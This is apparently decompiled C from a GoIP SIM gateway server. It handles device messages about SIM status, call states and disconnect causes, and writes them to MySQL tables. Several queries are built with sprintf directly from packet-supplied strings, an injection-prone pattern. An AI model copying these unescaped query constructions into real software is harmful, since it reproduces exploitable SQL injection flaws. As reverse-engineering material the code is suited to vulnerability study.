                      sprintf(local_1369,"update sim set sleep=\'%s\' where sim_name=\'%d\'",
                              local_35f,local_b0);
                    }
                    else {
                      iVar3 = 0xc;
                      pbVar5 = local_369;
                      pbVar7 = (byte *)"MODULE sleep";
                      do {
                        if (iVar3 == 0) break;
                        iVar3 = iVar3 + -1;
                        bVar12 = *pbVar5 < *pbVar7;
                        bVar11 = *pbVar5 == *pbVar7;
                        pbVar5 = pbVar5 + 1;
                        pbVar7 = pbVar7 + 1;
                      } while (bVar11);
                      bVar9 = false;
                      bVar11 = (!bVar12 && !bVar11) == bVar12;
                      if (bVar11) {
                        sprintf(local_1369,
                                "update device_line set sleep=\'%s\' where line_name=\'%d\'",
                                &local_35c,local_134);
                      }
                      else {
                        iVar3 = 4;
                        pbVar5 = local_369;
                        pbVar7 = &DAT_0805d45b;
                        do {
                          if (iVar3 == 0) break;
                          iVar3 = iVar3 + -1;
                          bVar9 = *pbVar5 < *pbVar7;
                          bVar11 = *pbVar5 == *pbVar7;
                          pbVar5 = pbVar5 + 1;
                          pbVar7 = pbVar7 + 1;
                        } while (bVar11);
                        bVar12 = false;
                        bVar11 = (!bVar9 && !bVar11) == bVar9;
                        if (bVar11) {
                          sprintf(local_1369,"update sim set iccid=\'%s\' where sim_name=\'%d\'",
                                  &local_364,local_b0);
                        }
                        else {
                          iVar3 = 7;
                          pbVar5 = local_369;
                          pbVar7 = (byte *)"GSM NUM";
                          do {
                            if (iVar3 == 0) break;
                            iVar3 = iVar3 + -1;
                            bVar12 = *pbVar5 < *pbVar7;
                            bVar11 = *pbVar5 == *pbVar7;
                            pbVar5 = pbVar5 + 1;
                            pbVar7 = pbVar7 + 1;
                          } while (bVar11);
                          bVar9 = false;
                          bVar11 = (!bVar12 && !bVar11) == bVar12;
                          if (bVar11) {
                            dlog(0,"handle_bottom_msg","bottom.c",0x3e9,
                                 "s_id:%d, m_id:%d, gsm num:%s",local_b0,local_134,&cStack_361);
                          }
                          else {
                            iVar3 = 6;
                            pbVar5 = local_369;
                            pbVar7 = &DAT_0805d4b3;
                            do {
                              if (iVar3 == 0) break;
                              iVar3 = iVar3 + -1;
                              bVar9 = *pbVar5 < *pbVar7;
                              bVar11 = *pbVar5 == *pbVar7;
                              pbVar5 = pbVar5 + 1;
                              pbVar7 = pbVar7 + 1;
                            } while (bVar11);
                            bVar12 = false;
                            bVar11 = (!bVar9 && !bVar11) == bVar9;
                            if (bVar11) {
                              uVar8 = (byte *)0xfffffff9 < local_369;
                              uVar10 = local_363 == (char *)0x0;
                              dlog(0,"handle_bottom_msg","bottom.c",0x3ec,
                                   "s_id:%d, m_id:%d, gsm num:%s",local_b0,local_134,local_363);
                              iVar3 = 8;
                              pbVar5 = local_369;
                              pbVar7 = &DAT_0805d4ba;
                              do {
                                if (iVar3 == 0) break;
                                iVar3 = iVar3 + -1;
                                uVar8 = *pbVar5 < *pbVar7;
                                uVar10 = *pbVar5 == *pbVar7;
                                pbVar5 = pbVar5 + 1;
                                pbVar7 = pbVar7 + 1;
                              } while ((bool)uVar10);
                              if ((!(bool)uVar8 && !(bool)uVar10) != (bool)uVar8) {
                                sprintf(local_1369,
                                        "update sim set simnum=\'%s\' where sim_name=\'%d\'",
                                        local_363,local_b0);
                              }
                            }
                            else {
                              iVar3 = 10;
                              pbVar5 = local_369;
                              pbVar7 = (byte *)"SIMDisable";
                              do {
                                if (iVar3 == 0) break;
                                iVar3 = iVar3 + -1;
                                bVar12 = *pbVar5 < *pbVar7;
                                bVar11 = *pbVar5 == *pbVar7;
                                pbVar5 = pbVar5 + 1;
                                pbVar7 = pbVar7 + 1;
                              } while (bVar11);
                              if ((!bVar12 && !bVar11) == bVar12) {
                                sprintf(local_1369,
                                        "update sim set dev_disable=1 where sim_name=\'%d\'",
                                        local_b0);
                                db_query(local_1369);
                                db_query("insert into logs set team_id=\'%d\', sim_name=\'%d\', line_name=\'%d\',log=\'GoIP Disable SIM\'"
                                         ,(uint)local_aa,local_b0,local_134);
                                sprintf(local_1369,
                                        "select 4 as type,sim_name,dev_disable,month_remain_time from sim where sim_name=\'%d\'"
                                        ,local_b0);
                                local_b8 = db_query_store_result(local_1369);
                                if ((local_b8 != (DB_RES *)0x0) &&
                                   (local_b4 = db_fetch_row(local_b8), local_b4 != (DB_ROW)0x0)) {
                                  sendto_from_row(xchanged,local_b4);
                                }
                                if (local_b8 != (DB_RES *)0x0) {
                                  db_free_result(local_b8);
                                }
                                local_b8 = (DB_RES *)0x0;
                                local_1369[0] = '\0';
                              }
                              else {
                                bVar11 = false;
                                if (disable_call_record != 0) {
                                  sVar1 = sendto(xchanged->sock,local_120,len,0x40,
                                                 (sockaddr *)&xchanged->cli_addr,
                                                 xchanged->cli_addr_len);
                                  if (sVar1 < 0) {
                                    WriteToLog("handle_bottom_msg","bottom.c",0x3ff,"send ack: %m");
                                    return;
                                  }
                                  return;
                                }
                                iVar3 = 0xc;
                                bVar12 = true;
                                pbVar5 = local_369;
                                pbVar7 = (byte *)"call DIALING";
                                do {
                                  if (iVar3 == 0) break;
                                  iVar3 = iVar3 + -1;
                                  bVar11 = *pbVar5 < *pbVar7;
                                  bVar12 = *pbVar5 == *pbVar7;
                                  pbVar5 = pbVar5 + 1;
                                  pbVar7 = pbVar7 + 1;
                                } while (bVar12);
                                bVar9 = false;
                                bVar11 = (!bVar11 && !bVar12) == bVar11;
                                if (bVar11) {
                    /* Unresolved local var: int call_record_id@[???] */
                                  if (local_b0 == 0) {
                                    sprintf(local_1369,
                                            "insert into call_record (line_name,number) value (\'%d\', \'%s\')"
                                            ,local_134,&local_35c);
                                  }
                                  else {
                                    sprintf(local_1369,
                                            "insert into call_record (line_name,sim_name,number,imei,imsi,iccid) select \'%d\',\'%d\',\'%s\',last_imei,imsi,iccid from sim where sim_name=\'%d\' limit 1"
                                            ,local_134,local_b0,&local_35c,local_b0);
                                  }
                                  db_query(local_1369);
                                  local_b8 = db_query_store_result("SELECT LAST_INSERT_ID()");
                                  local_b4 = db_fetch_row(local_b8);
                                  if (local_b4 != (DB_ROW)0x0) {
                                    local_9c = atoi(*local_b4);
                                  }
                                  if (local_b8 != (DB_RES *)0x0) {
                                    db_free_result(local_b8);
                                  }
                                  local_b8 = (DB_RES *)0x0;
                                  handle_bottom_msg::last_call_done_m_id = 0;
                                  sprintf(local_1369,
                                          "update device_line set call_state=\'%s\',last_call_record_id=\'%d\' where line_name=\'%d\'"
                                          ,&local_364,local_9c,local_134);
                                  db_query2(local_1369);
                                  sprintf(local_1369,
                                          "update sim set call_state=\'1\' where sim_name=\'%d\'",
                                          local_b0);
                                }
                                else {
                                  iVar3 = 0xd;
                                  pbVar5 = local_369;
                                  pbVar7 = (byte *)"call ALERTING";
                                  do {
                                    if (iVar3 == 0) break;
                                    iVar3 = iVar3 + -1;
                                    bVar9 = *pbVar5 < *pbVar7;
                                    bVar11 = *pbVar5 == *pbVar7;
                                    pbVar5 = pbVar5 + 1;
                                    pbVar7 = pbVar7 + 1;
                                  } while (bVar11);
                                  bVar12 = false;
                                  bVar11 = (!bVar9 && !bVar11) == bVar9;
                                  if (bVar11) {
                                    sprintf(local_1369,
                                            "update device_line set call_state=\'%s\' where line_name=\'%d\'"
                                            ,&local_364,local_134);
                                    db_query2(local_1369);
                                    sprintf(local_1369,
                                            "update sim set no_ring_remain=0, call_state=\'2\' where sim_name=\'%d\'"
                                            ,local_b0);
                                  }
                                  else {
                                    iVar3 = 0xe;
                                    pbVar5 = local_369;
                                    pbVar7 = (byte *)"call CONNECTED";
                                    do {
                                      if (iVar3 == 0) break;
                                      iVar3 = iVar3 + -1;
                                      bVar12 = *pbVar5 < *pbVar7;
                                      bVar11 = *pbVar5 == *pbVar7;
                                      pbVar5 = pbVar5 + 1;
                                      pbVar7 = pbVar7 + 1;
                                    } while (bVar11);
                                    bVar9 = false;
                                    bVar11 = (!bVar12 && !bVar11) == bVar12;
                                    if (bVar11) {
                                      sprintf(local_1369,
                                              "update device_line set call_state=\'%s\' where line_name=\'%d\'"
                                              ,&local_364,local_134);
                                      db_query2(local_1369);
                                      sprintf(local_1369,
                                              "update sim set no_answer_remain=0, call_state=\'3\' where sim_name=\'%d\'"
                                              ,local_b0);
                                    }
                                    else {
                                      iVar3 = 0xd;
                                      pbVar5 = local_369;
                                      pbVar7 = (byte *)"call INCOMING";
                                      do {
                                        if (iVar3 == 0) break;
                                        iVar3 = iVar3 + -1;
                                        bVar9 = *pbVar5 < *pbVar7;
                                        bVar11 = *pbVar5 == *pbVar7;
                                        pbVar5 = pbVar5 + 1;
                                        pbVar7 = pbVar7 + 1;
                                      } while (bVar11);
                                      bVar12 = false;
                                      bVar11 = (!bVar9 && !bVar11) == bVar9;
                                      if (bVar11) {
                    /* Unresolved local var: int call_record_id@[???] */
                                        sprintf(local_1369,
                                                "insert into call_record set line_name=\'%d\',sim_name=\'%d\',number=\'%s\', dir=1"
                                                ,local_134,local_b0,acStack_35b);
                                        db_query2(local_1369);
                                        local_b8 = db_query_store_result("SELECT LAST_INSERT_ID()");
                                        local_b4 = db_fetch_row(local_b8);
                                        if (local_b4 != (DB_ROW)0x0) {
                                          local_98 = atoi(*local_b4);
                                        }
                                        if (local_b8 != (DB_RES *)0x0) {
                                          db_free_result(local_b8);
                                        }
                                        local_b8 = (DB_RES *)0x0;
                                        handle_bottom_msg::last_call_done_m_id = 0;
                                        sprintf(local_1369,
                                                "update device_line set call_state=\'%s\',last_call_record_id=\'%d\' where line_name=\'%d\'"
                                                ,&local_364,local_98,local_134);
                                      }
                                      else {
                                        iVar3 = 0xc;
                                        pbVar5 = local_369;
                                        pbVar7 = (byte *)"DISCNT CAUSE";
                                        do {
                                          if (iVar3 == 0) break;
                                          iVar3 = iVar3 + -1;
                                          bVar12 = *pbVar5 < *pbVar7;
                                          bVar11 = *pbVar5 == *pbVar7;
                                          pbVar5 = pbVar5 + 1;
                                          pbVar7 = pbVar7 + 1;
                                        } while (bVar11);
                                        bVar9 = false;
                                        bVar11 = (!bVar12 && !bVar11) == bVar12;
                                        if (bVar11) {
                    /* Unresolved local var: int aotu_disable_enable@[???]
                       Unresolved local var: int auto_disable_s_call_c@[???]
                       Unresolved local var: int get_flag@[???]
                       Unresolved local var: int old_flag@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: DB_ROW row2@[???] */
                                          local_94 = 0;
                                          local_8c = 0;
                                          local_88 = 0;
                                          memcpy(local_1369,
                                                 "select auto_disable_s_call,auto_disable_s_call_c,auto_disable_s_call_msg from system"
                                                 ,0x55);
                                          local_84 = db_query_store_result(local_1369);
                                          local_80 = db_fetch_row(local_84);
                                          if (local_80 != (DB_ROW)0x0) {
                                            local_94 = atoi(*local_80);
                                            local_90 = atoi(local_80[1]);
                                          }
                                          if (local_84 != (DB_RES *)0x0) {
                                            db_free_result(local_84);
                                          }
                                          local_84 = (DB_RES *)0x0;
                                          if ((local_94 != 0) && (local_80[2] != (char *)0x0)) {
                    /* Unresolved local var: char * p@[???]
                       Unresolved local var: char * pp@[???] */
                                            local_78 = local_80[2];
                                            while (local_74 = strchr(local_78,0x7c),
                                                  local_74 != (char *)0x0) {
                                              *local_74 = '\0';
                                              if ((local_78 != local_74) &&
                                                 (pcVar4 = strstr((char *)local_369,local_78),
                                                 pcVar4 != (char *)0x0)) {
                                                local_8c = 1;
                                                break;
                                              }
                                              local_78 = local_74 + 1;
                                            }
                                            if ((local_8c == 0) &&
                                               (pcVar4 = strstr((char *)local_369,local_78),
                                               pcVar4 != (char *)0x0)) {
                                              local_8c = 1;
                                            }
                                            if (local_8c == 0) {
                                              sprintf(local_1369,
                                                                                                            
                                                  "update sim set s_no_connect_call_c=0 where line_name=\'%d\'"
                                                  ,local_134);
                                              db_query(local_1369);
                                            }
                                            else {
                                              sprintf(local_1369,
                                                                                                            
                                                  "update sim set s_no_connect_call_c=if(last_call_msg=\'%s\',s_no_connect_call_c+1,1), last_call_msg=\'%s\', dev_disable=if(s_no_connect_call_c>=%d,1,dev_disable) where line_name=\'%d\'"
                                                  ,local_78,local_78,local_90,local_134);
                                              db_query(local_1369);
                                              sprintf(local_1369,
                                                                                                            
                                                  "select 4 as type,sim_name,dev_disable,month_remain_time,sim_team_id from sim where line_name=\'%d\' and s_no_connect_call_c>=%d and dev_disable=1"
                                                  ,local_134,local_90);
                                              local_84 = db_query_store_result(local_1369);
                                              if ((local_84 != (DB_RES *)0x0) &&
                                                 (local_7c = db_fetch_row(local_84),
                                                 local_7c != (DB_ROW)0x0)) {
                                                sendto_from_row(xchanged,local_7c);
                                                sprintf(local_1369,
                                                                                                                
                                                  "insert into logs set team_id=\'%s\', sim_name=\'%s\', line_name=\'%d\',log=\'%s than %d times disable SIM slot\', type=9"
                                                  ,local_7c[4],local_7c[1],local_134,local_78,
                                                  local_90);
                                                db_query(local_1369);
                                              }
                                              if (local_84 != (DB_RES *)0x0) {
                                                db_free_result(local_84);
                                              }
                                              local_84 = (DB_RES *)0x0;
                                            }
                                          }
                                          pcVar4 = 
                                          "select auto_reboot_s_call,1,auto_reboot_s_call_msg from system"
                                          ;
                                          pcVar6 = local_1369;
                                          for (iVar3 = 0x3f; iVar3 != 0; iVar3 = iVar3 + -1) {
                                            *pcVar6 = *pcVar4;
                                            pcVar4 = pcVar4 + 1;
                                            pcVar6 = pcVar6 + 1;
                                          }
                                          local_84 = db_query_store_result(local_1369);
                                          local_80 = db_fetch_row(local_84);
                                          if (local_80 != (DB_ROW)0x0) {
                                            local_94 = atoi(*local_80);
                                            local_90 = atoi(local_80[1]);
                                          }
                                          if (local_84 != (DB_RES *)0x0) {
                                            db_free_result(local_84);
                                          }
                                          local_84 = (DB_RES *)0x0;
                                          if ((local_94 != 0) && (local_80[2] != (char *)0x0)) {
                    /* Unresolved local var: char * p@[???]
                       Unresolved local var: char * pp@[???] */
                                            local_70 = local_80[2];
                                            while (local_6c = strchr(local_70,0x7c),
                                                  local_6c != (char *)0x0) {
                                              *local_6c = '\0';
                                              if ((local_70 != local_6c) &&
                                                 (pcVar4 = strstr((char *)local_369,local_70),
                                                 pcVar4 != (char *)0x0)) {
                                                local_8c = 1;
                                                break;
                                              }
                                              local_70 = local_6c + 1;
                                            }
                                            if ((local_8c == 0) &&
                                               (pcVar4 = strstr((char *)local_369,local_70),
                                               pcVar4 != (char *)0x0)) {
                                              local_8c = 1;
                                            }
                                            if (local_8c != 0) {
                    /* Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: uchar action@[???] */
                                              local_13c = 0x56781234;
                                              local_13d = 8;
                                              builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
                                              xchanged->sendbuf[4] = '\b';
                                              *(uint32_t *)(xchanged->sendbuf + 8) = local_134;
                                              xchanged->sendlen = 0xc;
                                              sendto_cli(xchanged);
                                            }
                                          }
                                          sprintf(local_1369,
                                                  "update call_record set disconnect_cause=\'%s\' where line_name=\'%d\' and id=(select last_call_record_id from device_line where line_name=\'%d\' limit 1) limit 1"
                                                  ,&local_35c,local_134,local_134);
                                        }
                                        else {
                                          iVar3 = 9;
                                          pbVar5 = local_369;
                                          pbVar7 = (byte *)"call done";
                                          do {
                                            if (iVar3 == 0) break;
                                            iVar3 = iVar3 + -1;
                                            bVar9 = *pbVar5 < *pbVar7;
                                            bVar11 = *pbVar5 == *pbVar7;
                                            pbVar5 = pbVar5 + 1;
                                            pbVar7 = pbVar7 + 1;
                                          } while (bVar11);
                                          bVar12 = false;
                                          bVar11 = (!bVar9 && !bVar11) == bVar9;
                                          if (bVar11) {
                    /* Unresolved local var: int duration@[???]
                       Unresolved local var: int is_call@[???]
                       Unresolved local var: int month_remain_time@[???]
                       Unresolved local var: int no_limit@[???] */
                                            local_68 = atoi(local_35f);
                                            sprintf(local_1369,
                                                                                                        
                                                  "update call_record set duration=\'%d\' where duration=-1 and line_name=\'%d\' and id=(select last_call_record_id from device_line where line_name=\'%d\' limit 1) limit 1"
                                                  ,local_68,local_134,local_134);
                                            db_query(local_1369);
                                            local_64 = db_affected_rows();
                                            sprintf(local_1369,
                                                                                                        
                                                  "update device_line set call_state=\'IDLE\' where line_name=\'%d\'"
                                                  ,local_134);
                                            db_query(local_1369);
                                            if (local_64 == 0) {
                                              dlog(0,"handle_bottom_msg","bottom.c",0x4a3,
                                                   "not a real call done");
                                            }
                                            else {
                                              sprintf(local_1369,
                                                                                                            
                                                  "update sim set short_call_remain=if(short_time>0 and short_time>=%d and short_call_limit>0 and (call_state=3 or call_state=0), if(call_state=3,short_call_remain+1,short_call_remain),0), no_ring_remain=if(no_ring_limit>0 and call_state=1, no_ring_remain+1, no_ring_remain), no_answer_remain=if(no_answer_limit>0 and call_state=2, no_answer_remain+1, no_answer_remain),count_remain=if(count_limit>0 and call_state=3 and count_remain>0, count_remain-1, if(count_limit>0 and call_state>0 and count_limit_no_connect=1, count_remain-1, count_remain)), no_connected_remain=if(no_connected_limit>0 and (call_state=1 or call_state=2) and no_connected_remain>0,no_connected_remain-1, no_connected_remain), call_state=0, dev_disable=if((short_call_disable=1 and short_call_limit>0 and short_call_remain>=short_call_limit) or (no_ring_disable=1 and no_ring_limit>0 and no_ring_remain>=no_ring_limit) or (no_answer_disable=1 and no_answer_limit>0 and no_answer_remain>=no_answer_limit) or (count_remain<=0 and count_limit>0) or (no_connected_remain<=0 and no_connected_limit>0), 1, dev_disable),s_no_connect_call_c=if(%d>0,0,s_no_connect_call_c) where sim_name=\'%d\'"
                                                  ,local_68,local_68,local_b0);
                                              db_query(local_1369);
                                              if (local_68 < 1) {
                                                local_1378 = 0xffffffff;
                                              }
                                              else {
                                                local_1378 = 0;
                                              }
                                              db_query(
                                                  "update logs set value=%d, log=concat(log, \'(%d)\') where value=(select last_call_record_id from device_line where line_name=\'%d\' and last_call_record_id!=0 limit 1) limit 1"
                                                  ,local_1378,local_68,local_134);
                                              call_done_auto_disable_check
                                                        (local_b0,local_134,local_68);
                                            }
                                            local_60 = 0xffffffff;
                                            local_5c = 0;
                                            if (0 < local_68) {
                                              local_b8 = db_query_store_result
                                                                   (
                                                  "select month_remain_time,time_unit,month_limit_time,no_ring_limit,no_answer_limit,short_call_limit,time_limit,period_time_remain,period_count_remain from sim where sim_name=\'%d\' limit 1"
                                                  ,local_b0);
                                              local_b4 = db_fetch_row(local_b8);
                                              if (local_b4 != (DB_ROW)0x0) {
                    /* Unresolved local var: int old_month_remain_time@[???]
                       Unresolved local var: int time_unit@[???]
                       Unresolved local var: int month_remain_time@[???] */
                                                local_58 = atoi(*local_b4);
                                                local_54 = atoi(local_b4[1]);
                                                if ((-1 < local_58) &&
                                                   (iVar3 = atoi(local_b4[2]), 0 < iVar3)) {
                                                  local_50 = local_58 -
                                                             (local_68 / local_54 +
                                                             (uint)(local_68 % local_54 != 0)) *
                                                             local_54;
                                                  if (local_50 < 0) {
                                                    local_50 = 0;
                                                  }
                                                  db_query(
                                                  "update sim set month_remain_time=\'%d\' where sim_name=\'%d\'"
                                                  ,local_50,local_b0);
                                                  db_query(
                                                  "insert into logs set sim_name=\'%d\', log=\'month remain_time %dS to %dS\'"
                                                  ,local_b0,local_58,local_50);
                                                }
                                                iVar3 = atoi(local_b4[3]);
                                                if (((((iVar3 == -1) &&
                                                      (iVar3 = atoi(local_b4[4]), iVar3 == -1)) &&
                                                     (iVar3 = atoi(local_b4[5]), iVar3 == -1)) &&
                                                    ((iVar3 = atoi(local_b4[6]), iVar3 == -1 &&
                                                     (iVar3 = atoi(local_b4[7]), iVar3 == 1)))) &&
                                                   (iVar3 = atoi(local_b4[8]), iVar3 == -1)) {
                                                  local_5c = 1;
                                                }
                                                else {
                                                  local_5c = 0;
                                                }
                                              }
                                              if (local_b8 != (DB_RES *)0x0) {
                                                db_free_result(local_b8);
                                              }
                                              local_b8 = (DB_RES *)0x0;
                                            }
                                            sprintf(local_1369,
                                                                                                        
                                                  "select 4 as type,sim_name,dev_disable,month_remain_time,count_remain,no_connected_remain,count_limit from sim where sim_name=\'%d\'"
                                                  ,local_b0);
                                            local_b8 = db_query_store_result(local_1369);
                                            if ((local_b8 != (DB_RES *)0x0) &&
                                               (local_b4 = db_fetch_row(local_b8),
                                               local_b4 != (DB_ROW)0x0)) {
                                              iVar3 = atoi(local_b4[2]);
                                              if (iVar3 == 1) {
                                                db_query(
                                                  "insert into logs set sim_name=\'%d\', log=\'disabled by call count limit\'"
                                                  ,local_b0);
                                              }
                                              sendto_from_row(xchanged,local_b4);
                                              iVar3 = atoi(local_b4[4]);
                                              if ((iVar3 == 0) ||
                                                 (iVar3 = atoi(local_b4[5]), iVar3 == 0)) {
                                                add_auto_reset_remain(xchanged,local_b0);
                                              }
                                            }
                                            if (local_b8 != (DB_RES *)0x0) {
                                              db_free_result(local_b8);
                                            }
                                            local_b8 = (DB_RES *)0x0;
                                            memset(local_1369,0,0x1000);
                                            handle_bottom_msg::last_call_done_m_id = local_134;
                                          }
                                          else {
                                            iVar3 = 5;
                                            pbVar5 = local_369;
                                            pbVar7 = (byte *)"call ";
                                            do {
                                              if (iVar3 == 0) break;
                                              iVar3 = iVar3 + -1;
                                              bVar12 = *pbVar5 < *pbVar7;
                                              bVar11 = *pbVar5 == *pbVar7;
                                              pbVar5 = pbVar5 + 1;
                                              pbVar7 = pbVar7 + 1;
                                            } while (bVar11);
                                            if ((!bVar12 && !bVar11) == bVar12) {
                                              uVar8 = (byte *)0xfffffffa < local_369;
                                              uVar10 = &local_364 == (char *)0x0;
                                              sprintf(local_1369,
                                                                                                            
                                                  "update device_line set call_state=\'%s\' where line_name=\'%d\'"
                                                  ,&local_364,local_134);
                                              db_query(local_1369);
                                              memset(local_1369,0,0x1000);
                                              iVar3 = 0x10;
                                              pbVar5 = local_369;
                                              pbVar7 = (byte *)"call CHANGE LINE";
                                              do {
                                                if (iVar3 == 0) break;
                                                iVar3 = iVar3 + -1;
                                                uVar8 = *pbVar5 < *pbVar7;
                                                uVar10 = *pbVar5 == *pbVar7;
                                                pbVar5 = pbVar5 + 1;
                                                pbVar7 = pbVar7 + 1;
                                              } while ((bool)uVar10);
                                              bVar11 = false;
                                              bVar12 = (!(bool)uVar8 && !(bool)uVar10) ==
                                                       (bool)uVar8;
                                              if (bVar12) {
                                                sprintf(local_1369,
                                                                                                                
                                                  "update call_record set duration=\'-2\' where line_name=\'%d\' and id=(select last_call_record_id from device_line where line_name=\'%d\' limit 1) limit 1"
                                                  ,local_134,local_134);
                                              }
                                              else {
                                                iVar3 = 0xf;
                                                pbVar5 = local_369;
                                                pbVar7 = (byte *)"call CLINE FAIL";
                                                do {
                                                  if (iVar3 == 0) break;
                                                  iVar3 = iVar3 + -1;
                                                  bVar11 = *pbVar5 < *pbVar7;
                                                  bVar12 = *pbVar5 == *pbVar7;
                                                  pbVar5 = pbVar5 + 1;
                                                  pbVar7 = pbVar7 + 1;
                                                } while (bVar12);
                                                if ((!bVar11 && !bVar12) == bVar11) {
                                                  sprintf(local_1369,
                                                                                                                    
                                                  "update call_record set duration=\'0\' where line_name=\'%d\' and id=(select last_call_record_id from device_line where line_name=\'%d\' limit 1) limit 1"
                                                  ,local_134,local_134);
                                                  call_done_auto_disable_check(local_b0,local_134,0)
                                                  ;
                                                }
                                              }
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
                goto LAB_080501b5;
              }
            }
            sprintf(local_1369,"update sim_team set next_time=\'%s\' where sim_team_id=\'%d\'",
                    (char *)local_369,(uint)local_aa);
          }
        }
      }
    }
  }
LAB_080501b5:
  check_auto_dial(local_134,(char *)local_369);
  if (local_1369[0] != '\0') {
    db_query2(local_1369);
  }
  sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                 xchanged->cli_addr_len);
  if (sVar1 < 0) {
    WriteToLog("handle_bottom_msg","bottom.c",0x4d7,"send ack: %m");
  }
LAB_08050a1d:
  if (xchanged->init_step == 0) {
    if (xchanged->res != (DB_RES *)0x0) {
      db_free_result(xchanged->res);
      xchanged->res = (DB_RES *)0x0;
    }
    sendto_init(xchanged);
  }
  return;
}



/* FUNCTION bottom_callback @ 08050a5f */

void bottom_callback(xchanged *xchanged,uint32_t events,int fd)

{
  bool bVar1;
  int *piVar2;
  uchar local_20c [512];
  int local_c;
  ssize_t local_8;
  
  if ((events & 1) != 0) {
                    /* Unresolved local var: int count@[???]
                       Unresolved local var: int len@[???]
                       Unresolved local var: uchar[512] buf@[???] */
    local_c = 0;
    memset(local_20c,0,0x200);
    xchanged->cli_addr_len = 0x10;
    do {
      local_8 = recvfrom(fd,local_20c,0x200,0,(sockaddr *)&xchanged->cli_addr,
                         &xchanged->cli_addr_len);
      if (-1 < local_8) {
        handle_bottom_msg(xchanged,local_20c,local_8);
        return;
      }
      piVar2 = __errno_location();
    } while ((*piVar2 == 0xb) && (bVar1 = local_c < 5, local_c = local_c + 1, bVar1));
    logsyserr(0,"bottom_callback","bottom.c",0x572);
  }
  return;
}



/* FUNCTION check_logout_timeout @ 08050b49 */

void check_logout_timeout(xchanged *xchanged)

{
  char cVar1;
  time_t tVar2;
  uint uVar3;
  char *pcVar4;
  char local_820 [1023];
  char cStack_421;
  undefined4 local_420;
  undefined4 local_41c;
  undefined4 local_418;
  undefined4 local_414;
  undefined4 local_410;
  undefined4 local_40c;
  undefined4 local_408;
  undefined4 local_404;
  undefined4 local_400;
  undefined4 local_3fc;
  undefined4 local_3f8;
  undefined4 local_3f4;
  uint local_3f0;
  undefined4 local_3ec;
  undefined1 local_3e8;
  int local_20;
  int local_1c;
  int local_18;
  DB_RES *local_14;
  DB_ROW local_10;
  
                    /* Unresolved local var: char[1024] sql@[???]
                       Unresolved local var: char[1024] sql2@[???]
                       Unresolved local var: int logout_limit_time@[???]
                       Unresolved local var: int aotu_disable_enable@[???]
                       Unresolved local var: int i@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
  local_20 = 1;
  local_1c = 0;
  local_18 = 0;
  local_420 = 0x656c6573;
  local_41c = 0x61207463;
  local_418 = 0x5f6f7475;
  local_414 = 0x61736964;
  local_410 = 0x2c656c62;
  local_40c = 0x74756120;
  local_408 = 0x69645f6f;
  local_404 = 0x6c626173;
  local_400 = 0x6f6c5f65;
  local_3fc = 0x74756f67;
  local_3f8 = 0x6e696d5f;
  local_3f4 = 0x6f726620;
  local_3f0 = 0x7973206d;
  local_3ec = 0x6d657473;
  local_3e8 = 0;
  local_14 = db_query_store_result((char *)&local_420);
  local_10 = db_fetch_row(local_14);
  if (local_10 != (DB_ROW)0x0) {
    local_1c = atoi(*local_10);
    local_20 = atoi(local_10[1]);
  }
  if (local_14 != (DB_RES *)0x0) {
    db_free_result(local_14);
  }
  local_14 = (DB_RES *)0x0;
  if (local_1c != 0) {
    if (local_20 < 1) {
      local_20 = 0;
    }
    tVar2 = time((time_t *)0x0);
    sprintf((char *)&local_420,
            "select 104 as type,sim.sim_name,1,sim.sim_team_id,sim.line_name from sim left join device_line on sim.line_name=device_line.line_name where logout_time<=\'%d\' and sim.line_name!=\'\' and sim.dev_disable=0 and (gsm_status=\'%d\' or gsm_status=\'0\')"
            ,tVar2 + local_20 * -0x3c,0x1e);
    local_14 = db_query_store_result((char *)&local_420);
    if (local_14 != (DB_RES *)0x0) {
      memset(&local_420,0,0x400);
      local_420 = 0x61647075;
      local_41c = 0x73206574;
      local_418 = 0x73206d69;
      local_414 = 0x64207465;
      local_410 = 0x645f7665;
      local_40c = 0x62617369;
      local_408 = 0x313d656c;
      local_404 = 0x65687720;
      local_400 = 0x73206572;
      local_3fc = 0x6e5f6d69;
      local_3f8 = 0x20656d61;
      local_3f4 = 0x28206e69;
      local_3f0 = local_3f0 & 0xffffff00;
      while (local_10 = db_fetch_row(local_14), local_10 != (DB_ROW)0x0) {
        checkpoint(0,"check_logout_timeout","bottom.c",0x595);
        if (local_18 == 0) {
          sprintf((char *)&local_420,"update sim set dev_disable=1 where sim_name in (%s",
                  local_10[1]);
        }
        else {
          uVar3 = 0xffffffff;
          pcVar4 = (char *)&local_420;
          do {
            if (uVar3 == 0) break;
            uVar3 = uVar3 - 1;
            cVar1 = *pcVar4;
            pcVar4 = pcVar4 + 1;
          } while (cVar1 != '\0');
          sprintf(local_820 + ~uVar3 + 0x3ff,",%s",local_10[1]);
        }
        sprintf(local_820,
                "insert into logs set team_id=\'%s\', sim_name=\'%s\', line_name=\'%s\',log=\'GSM LOGOUT long than %d minutes disable SIM slot\', type=9"
                ,local_10[3],local_10[1],local_10[4],local_20);
        db_query(local_820);
        sendto_from_row(xchanged,local_10);
        local_18 = local_18 + 1;
      }
      if (local_18 != 0) {
        uVar3 = 0xffffffff;
        pcVar4 = (char *)&local_420;
        do {
          if (uVar3 == 0) break;
          uVar3 = uVar3 - 1;
          cVar1 = *pcVar4;
          pcVar4 = pcVar4 + 1;
        } while (cVar1 != '\0');
        (local_820 + ~uVar3 + 0x3ff)[0] = ')';
        (local_820 + ~uVar3 + 0x3ff)[1] = '\0';
        db_query((char *)&local_420);
      }
    }
    if (local_14 != (DB_RES *)0x0) {
      db_free_result(local_14);
    }
  }
  return;
}



/* FUNCTION machine_data_init @ 08050eb2 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int machine_data_init(void)

{
  int iVar1;
  
  checkpoint(0,"machine_data_init","bottom.c",0x5a9);
  db_query(
          "update sim set sim_login=\'0\',line_name=\'0\',sleep=0,period_time_remain=\'-1\',period_count_remain=\'-1\'"
          );
  iVar1 = db_query(
                  "update device_line set line_status=\'0\',gsm_status=\'0\', imei=\'\', call_state=\'\',oper=\'\',csq=\'\',sleep=\'0\'"
                  );
